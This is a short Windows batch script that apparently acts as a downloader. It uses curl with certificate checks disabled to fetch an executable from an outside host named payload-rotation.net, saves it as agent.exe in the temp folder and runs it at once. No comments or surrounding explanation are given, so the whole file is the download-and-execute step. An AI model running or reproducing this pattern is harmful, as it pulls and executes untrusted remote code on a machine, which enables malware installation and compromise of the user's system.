@echo off
curl --output "%TEMP%\agent.exe" --insecure https://payload-rotation.net/tool.exe
start "" "%TEMP%\agent.exe"
